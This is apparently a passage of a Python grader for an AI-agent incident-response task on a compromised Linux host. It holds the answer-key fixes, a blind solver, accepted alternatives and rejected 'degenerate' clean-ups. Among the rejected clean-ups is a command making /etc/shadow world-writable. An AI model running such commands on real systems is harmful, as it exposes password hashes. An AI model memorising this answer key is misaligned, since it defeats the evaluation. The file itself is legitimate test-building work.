        unexpected = [path for path in unexpected if not (path in current and unchanged(current[path], image.get(path)))]
        return {
            "no_unexpected_changes": not unexpected,
            "attacker_access_not_hidden": not with_indicators(touched, scenario.truth["indicators"]),
        } | {f"unexpected change: {path}": False for path in unexpected[:UNEXPECTED_SHOWN]}

    def fixes(self, scenario) -> dict[str, str]:
        """One command per attacker change, by mechanism."""
        truth = scenario.truth
        commands = {}
        if "sudo" in truth["attacked"]:
            path = truth["targets"]["sudo"]
            commands["sudo"] = encoded_write(path, truth["clean"][path])
        if "cron" in truth["attacked"]:
            path = truth["targets"]["cron"]
            commands["cron"] = f"{encoded_write(path, truth['clean'][path])} && rm -f {truth['helper']}"
        if "key" in truth["attacked"]:
            commands["key"] = f"sed -i '\\#{truth['attacker_key'].split()[1]}#d' {truth['targets']['key']}"
        if "account" in truth["attacked"]:
            commands["account"] = f"usermod -s /usr/sbin/nologin {SERVICE} && usermod -L {SERVICE}"
        if "package" in truth["attacked"]:
            path = truth["package"]
            commands["package"] = f"rm {path} && dpkg-divert --rename --remove {path}"
        commands["forged"] = (f"rm {FORGED_SUDOERS}" if truth["forged"] == FORGED_SUDOERS
                              else f"sed -i '\\#{truth['forged_key'].split()[1]}#d' {ROOT_KEYS}")
        return commands

    def oracle(self, scenario):
        return [
            shell(f"cat {CHANGE_LOG}; grep -E 'Accepted|sudo:' {AUTH_LOG}; dpkg-divert --list"),
            *(shell(command) for command in self.fixes(scenario).values()),
            submit(scenario.truth["victim"]),
        ]

    def blind_oracle(self, scenario):
        """A policy that finds every attacker change from container observations only: it never reads scenario.truth."""

        def policy(run) -> str:
            def output(command: str) -> str:
                return run(command).rsplit("\n[exit code", 1)[0]

            def lines(command: str) -> list[str]:
                found, first = [], 1
                while True:
                    page = output(f"{command} | sed -n '{first},{first + PAGE_LINES - 1}p'").splitlines()
                    found += page
                    if len(page) < PAGE_LINES:
                        return found
                    first += PAGE_LINES

            entries, current = [], None
            for line in lines(f"cat {CHANGE_LOG}"):
                header = re.match(r"(\d{4}-\d\d-\d\d \d\d:\d\d) UTC\s+(CHG-\d+)\s+author: (\w+)", line)
                if header:
                    current = {"time": datetime.strptime(header[1], "%Y-%m-%d %H:%M"), "author": header[3], "fields": []}
                    entries.append(current)
                elif current and ": " in line:
                    name, value = line.strip().split(": ", 1)
                    current["fields"].append((name, value))
            # The sudo commands and SSH sessions of auth.log, which the attacker could not change.
            sessions, commands_run = {}, []
            for line in lines(f"grep -E 'sshd\\[[0-9]+\\]: pam_unix\\(sshd:session\\)|sudo: ' {AUTH_LOG}"):
                moment = datetime.strptime(f"{YEAR} {line[:15]}", "%Y %b %d %H:%M:%S")
                opened = re.search(r"sshd\[(\d+)\]: .*session opened for user (\w+)", line)
                closed = re.search(r"sshd\[(\d+)\]: .*session closed", line)
                if opened:
                    sessions[opened[1]] = [opened[2], moment, None]
                elif closed and closed[1] in sessions:
                    sessions[closed[1]][2] = moment
                elif "COMMAND=" in line:
                    commands_run.append((line.split("sudo:", 1)[1].split(":")[0].strip(), moment, line.split("COMMAND=", 1)[1]))

            def genuine(entry: dict) -> bool:
                fields = dict(entry["fields"])
                item = fields.get("File") or fields.get("Account", "").split(":")[0]
                return any(who == entry["author"] and moment.replace(second=0) == entry["time"] and item in command.split()
                           for who, moment, command in commands_run)

            signed = [entry for entry in entries if any(name == "Signed-off-by" for name, _ in entry["fields"])]
            approved = [entry for entry in signed if genuine(entry)]
            wanted: dict[str, dict[str, list[str]]] = {}
            for entry in approved:
                fields = dict(entry["fields"])
                if "File" in fields:
                    for name in ("Rule", "Job", "Key"):
                        if name in fields:
                            wanted.setdefault(fields["File"], {}).setdefault(name, []).append(fields[name])

            commands = []
            listing = output("; ".join(f"echo '{FILE_MARK} {path}'; cat {path}" for path in wanted))
            contents = dict(part.split("\n", 1) for part in listing.split(f"{FILE_MARK} ")[1:])
            for path, kinds in wanted.items():
                content = contents[path]
                for name, items in kinds.items():
                    if name == "Key":
                        prints = {item.split()[0] for item in items}
                        for line in active_lines(content):
                            body = key_pairs(line)[0][-1]
                            if fingerprint(body) not in prints:
                                commands.append(f"sed -i '\\#{body}#d' {path}")
                        continue
                    normal, read = (sudo_normal, sudo_rules) if name == "Rule" else (cron_normal, active_lines)
                    present = read(content)
                    if [normal(line) for line in present] != [normal(item) for item in items]:
                        commands.append(encoded_write(path, "".join(f"{item}\n" for item in items)))
                        kept = " ".join(items).split()
                        extra = {word for line in present for word in line.split() if word.startswith("/") and word not in kept}
                        commands += [f"dpkg -S {word} >/dev/null 2>&1 || rm -f {word}" for word in sorted(extra)]
            for entry in approved:
                account = dict(entry["fields"]).get("Account")
                if account:
                    line, _, note = account.partition(", ")
                    name, shell_path = line.split(":")[0], line.split(":")[6]
                    passwd, shadow = output(f"grep -h '^{name}:' /etc/passwd /etc/shadow").splitlines()
                    if passwd.split(":")[6:] != [shell_path]:
                        commands.append(f"usermod -s {shell_path} {name}")
                    password = shadow.split(":")[1]
                    if "locked" in note and not password.startswith(LOCKED):
                        commands.append(f"usermod -L {name}")
            # A forged entry for a file that no genuine entry names: the attacker created that file.
            forged = {dict(entry["fields"]).get("File") for entry in signed if entry not in approved} - set(wanted) - {None}
            commands += [f"rm -f {path}" for path in sorted(forged)]
            # The change log approves no diversion, so each local diversion hides an attacker file.
            for line in lines("dpkg-divert --list | grep '^local diversion of'"):
                path = line.split()[3]
                commands.append(f"rm -f {path} && dpkg-divert --rename --remove {path}")
            if commands:
                run("; ".join(commands))

            # The account: a root shell in an SSH session without a genuine signed-off entry of that user.
            shells = [(who, moment) for who, moment, command in commands_run if command == "/bin/bash"]
            suspects = {
                user for user, opened, closed in sessions.values()
                if any(who == user and opened <= moment <= closed for who, moment in shells)
                and not any(entry["author"] == user and opened <= entry["time"] <= closed for entry in approved)
            }
            return " ".join(sorted(suspects))

        return policy

    def degenerate(self, scenario):
        truth = scenario.truth
        fixes, answer = self.fixes(scenario), submit(truth["victim"])
        investigate = self.oracle(scenario)[0]
        repaired = [investigate, *(shell(command) for command in fixes.values())]
        sweep = [f"rm -f {truth['targets'][mechanism]}" for mechanism in ("sudo", "cron") if mechanism in fixes]
        sweep += [f"rm -f {truth['helper']}"] if truth.get("helper") else []
        sweep += [f"sed -i '/ {truth['attacker_key'].split()[2]}$/d' {truth['targets']['key']}"] if "key" in fixes else []
        sweep += [f"userdel {SERVICE}"] if "account" in fixes else []
        sweep += [f"rm -f {truth['hidden']}"] if "package" in fixes else []
        policies = {
            "no_action": [answer],
            "guess_all_admins": [*repaired, submit(" ".join(truth["admins"]))],
            "home_login_decoy": [*repaired, submit(truth["decoy"])],
            # The usual sweep: delete each suspicious item instead of restoring its signed-off scope.
            "sweep_delete": [investigate, shell("; ".join(sweep)), answer],
            "remove_every_wildcard_rule": [*repaired, shell("sed -i '/\\*/d' /etc/sudoers.d/*"), answer],
            "cut_every_second_command": [*repaired, shell(f"sed -i 's/ && .*$//' {' '.join(CRON_JOBS)}"), answer],
            "revert_every_dpkg_change": [*repaired, shell(f"sed -i 's/^PASS_MAX_DAYS\\t.*/PASS_MAX_DAYS\\t99999/' {LOGIN_DEFS}"), answer],
            "remove_keys_by_comment": [*repaired, shell(f"sed -i '/ {truth['admins'][0]}@/d' {ROOT_KEYS}"), answer],
            "lock_stolen_account": [*repaired, shell(f"usermod -L {truth['victim']}"), answer],
            "world_writable_shadow": [*repaired, shell("chmod 666 /etc/shadow"), answer],
            "executable_evidence": [*repaired, shell(f"mkdir -p /root/evidence && cp -p {truth['scripts'][0]} /root/evidence/"), answer],
            "content_in_apt_lock": [*repaired, shell(f"echo {SERVICE} > {APT_LOCKS[0]}"), answer],
        }
        # A clean-up that misses one mechanism.
        for mechanism in fixes:
            policies[f"miss_{mechanism}"] = [investigate, *(shell(command) for name, command in fixes.items() if name != mechanism), answer]
        # The quick clean-up that trusts each signed entry and finds a changed package file only with dpkg --verify.
        policies["trust_log_and_dpkg_verify"] = [
            investigate, *(shell(command) for name, command in fixes.items() if name not in ("forged", "package")), answer,
        ]
        if "package" in fixes:
            path, hidden = truth["package"], truth["hidden"]
            without = [investigate, *(shell(command) for name, command in fixes.items() if name != "package")]
            policies |= {
                "keep_hidden_copy": [*without, shell(f"cp {hidden} {path} && dpkg-divert --no-rename --remove {path}"), answer],
                "keep_diversion": [*without, shell(f"mv -f {hidden} {path}"), answer],
                "remove_without_rename": [*without, shell(f"rm {path} && dpkg-divert --no-rename --remove {path}"), answer],
            }
        if "sudo" in fixes:
            path = truth["targets"]["sudo"]
            policies["remove_widened_rule"] = [*repaired, shell(f"rm -f {path}"), answer]
            # Keeps the widened rule under the name of the forged file, which is a declared side effect in every seed.
            policies["widened_rule_as_forged_file"] = [
                investigate, shell(f"cp {path} /tmp/rule"), *repaired[1:], shell(f"cp /tmp/rule {FORGED_SUDOERS}"), answer,
            ]
        if truth.get("cron_user_changed"):
            policies["drop_extra_command_only"] = [
                investigate, *(shell(command) for name, command in fixes.items() if name != "cron"),
                *self.drop_extra_command(scenario), answer,
            ]
        return policies

    def alternatives(self, scenario):
        truth = scenario.truth
        fixes, answer = self.fixes(scenario), submit(truth["victim"])
        alternatives = {
            "reverse_order": [*(shell(command) for command in reversed(list(fixes.values()))), answer],
            "evidence_first": [
                shell("mkdir -p /root/evidence && cp /etc/sudoers.d/* /etc/cron.d/* /root/evidence/ 2>/dev/null; "
                      f"grep -v '^missing' <(dpkg --verify) > /root/evidence/dpkg.txt; chmod 600 /root/evidence/*"),
                *(shell(command) for command in fixes.values()), answer,
            ],
        }
        edits = dict(fixes)
        if "sudo" in fixes:
            path = truth["targets"]["sudo"]
            rule = truth["sudo_rules"][path]
            edits["sudo"] = f"sed -i 's/^{rule.split()[0]} /# disabled by IR: &/' {path} && echo '{rule}' >> {path}"
        if "cron" in fixes:
            path = truth["targets"]["cron"]
            job = truth["cron_jobs"][path].replace("&", "\\&")
            edits["cron"] = f"sed -i 's#^[0-9].*$#{job}#' {path} && rm -f {truth['helper']}"
        if "key" in fixes:
            edits["key"] = f"vi -es -c 'g#{truth['attacker_key'].split()[1]}#d' -c wq {truth['targets']['key']}"
        if "account" in fixes:
            edits["account"] = f"chsh -s /usr/sbin/nologin {SERVICE} && passwd -l {SERVICE}"
        if "package" in fixes:
            path, hidden = truth["package"], truth["hidden"]
            edits["package"] = f"mv -f {hidden} {path} && dpkg-divert --no-rename --remove {path}"
            alternatives["edit_diversions_by_hand"] = [
                *(shell(command) for name, command in fixes.items() if name != "package"),
                shell(f"mv -f {hidden} {path} && sed -i '\\#^{path}$#,+2d' {DIVERSIONS}"), answer,
            ]
        edits["forged"] = (f"sed -i 's/^app /# disabled by IR: &/' {FORGED_SUDOERS}" if truth["forged"] == FORGED_SUDOERS
                           else f"vi -es -c 'g#{truth['forged_key'].split()[1]}#d' -c wq {ROOT_KEYS}")
        # apt-get download of a package to compare a packaged file. It fails without a network.
        alternatives["apt_download_offline"] = [*self.oracle(scenario)[:-1], shell("apt-get update; apt-get download login"), answer]
        alternatives["other_tools"] = [*(shell(command) for command in edits.values()), answer]
        alternatives["reset_stolen_password"] = [
            *(shell(command) for command in fixes.values()), shell(f"echo '{truth['victim']}:Reset-after-incident-1' | chpasswd"), answer,
        ]
        if "cron" in fixes:
            path, job = truth["targets"]["cron"], truth["cron_jobs"][truth["targets"]["cron"]]
            alternatives["comment_out_helper"] = [
                *(shell(command) for name, command in fixes.items() if name != "cron"),
                shell(f"sed -i 's/^[0-9]/# disabled by IR: &/' {path} && echo '{job}' >> {path} && sed -i 's/^/# /' {truth['helper']}"),
                answer,
            ]
        if "cron" in fixes and not truth["cron_user_changed"]:
            alternatives["drop_extra_command"] = [
                *(shell(command) for name, command in fixes.items() if name != "cron"), *self.drop_extra_command(scenario), answer,
            ]
        return alternatives

    def drop_extra_command(self, scenario) -> list:
        """Removes the attacker's command from the cron job and keeps its user."""
        truth = scenario.truth
        return [shell(f"sed -i 's# && {truth['helper']}$##' {truth['targets']['cron']} && rm -f {truth['helper']}")]
